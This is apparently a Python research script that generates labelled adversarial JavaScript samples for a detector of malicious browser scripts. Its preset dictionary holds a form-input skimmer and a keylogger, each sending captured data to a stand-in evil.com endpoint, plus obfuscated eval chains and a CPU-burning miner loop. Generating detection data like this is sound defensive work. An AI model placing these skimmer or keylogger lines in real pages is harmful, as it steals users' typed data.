#!/usr/bin/env python3
"""Paper 5 D2: Generate adversarial JS payloads for runtime telemetry."""
import json
import pathlib
import hashlib
from datetime import datetime, timezone

# Adversarial presets (javascript-obfuscator style)
ADVERSARIAL_PRESETS = {
    'eval_chain_depth_3': {
        'description': 'Nested eval() calls (depth 3)',
        'payload': 'eval("eval(\\"eval(\\\\\\"console.log(1)\\\\\\")\\")")',
        'category': 'obfuscation',
    },
    'eval_chain_depth_5': {
        'description': 'Nested eval() calls (depth 5)',
        'payload': 'eval("eval(\\"eval(\\\\\\"eval(\\\\\\\\\\\\\\"console.log(1)\\\\\\\\\\\\\\")\\\\\\")\\")")',
        'category': 'obfuscation',
    },
    'string_split_obfuscation': {
        'description': 'String splitting to hide keywords',
        'payload': 'var a="ev";var b="al";var c=a+b;window[c]("console.log(1)")',
        'category': 'obfuscation',
    },
    'hex_encoding': {
        'description': 'Hex-encoded function calls',
        'payload': 'var f=String.fromCharCode(101,118,97,108);f("console.log(1)")',
        'category': 'obfuscation',
    },
    'base64_exec': {
        'description': 'Base64-encoded execution',
        'payload': 'var code=atob("Y29uc29sZS5sb2coMSk=");eval(code)',
        'category': 'obfuscation',
    },
    'skimmer_data_exfil': {
        'description': 'Credit card skimmer pattern',
        'payload': 'document.querySelectorAll("input[type=text]").forEach(e=>{fetch("https://evil.com/steal",{method:"POST",body:e.value})})',
        'category': 'skimmer',
    },
    'keylogger_pattern': {
        'description': 'Keyboard event listener (keylogger)',
        'payload': 'document.addEventListener("keypress",e=>{fetch("https://evil.com/keys",{method:"POST",body:e.key})})',
        'category': 'skimmer',
    },
    'crypto_miner': {
        'description': 'Cryptojacking pattern (high CPU)',
        'payload': 'while(true){for(let i=0;i<1e6;i++)Math.sqrt(i)}',
        'category': 'miner',
    },
    'dom_manipulation_burst': {
        'description': 'Rapid DOM manipulation',
        'payload': 'for(let i=0;i<1000;i++){var d=document.createElement("div");d.id="x"+i;document.body.appendChild(d)}',
        'category': 'behavioral',
    },
    'timing_mimicry': {
        'description': 'Human-like timing with jitter',
        'payload': 'function delay(ms){return new Promise(r=>setTimeout(r,ms+Math.random()*200))}async function f(){await delay(500);console.log("a");await delay(800);console.log("b")}',
        'category': 'mimicry',
    },
}

def generate_adversarial_traces(output_dir, n_per_preset=2):
    """Generate synthetic adversarial traces for each preset."""
    output_dir = pathlib.Path(output_dir)
    output_dir.mkdir(parents=True, exist_ok=True)
    
    traces = []
    for preset_name, preset_data in ADVERSARIAL_PRESETS.items():
        for i in range(n_per_preset):
            trace_id = f"adversarial_{preset_name}_{i}"
            trace = {
                'trace_id': trace_id,
                'preset': preset_name,
                'description': preset_data['description'],
                'category': preset_data['category'],
                'payload': preset_data['payload'],
                'payload_hash': hashlib.sha256(preset_data['payload'].encode()).hexdigest(),
                'generated_at': datetime.now(timezone.utc).isoformat(),
                'runtime': 'v8_chrome',
                'label': 1,  # bot/adversarial
            }
            traces.append(trace)
            
            # Save individual trace
            out_path = output_dir / f"{trace_id}.json"
            with open(out_path, 'w') as f:
                json.dump(trace, f, indent=2)
    
    # Save manifest
    manifest = {
        'n_traces': len(traces),
        'n_presets': len(ADVERSARIAL_PRESETS),
        'categories': list(set(t['category'] for t in traces)),
        'generated_at': datetime.now(timezone.utc).isoformat(),
    }
    with open(output_dir / 'manifest.json', 'w') as f:
        json.dump(manifest, f, indent=2)
    
    print(f"✓ Generated {len(traces)} adversarial traces in {output_dir}")
    print(f"  Categories: {manifest['categories']}")
    return traces

if __name__ == '__main__':
    traces = generate_adversarial_traces('paper5/adversarial', n_per_preset=2)
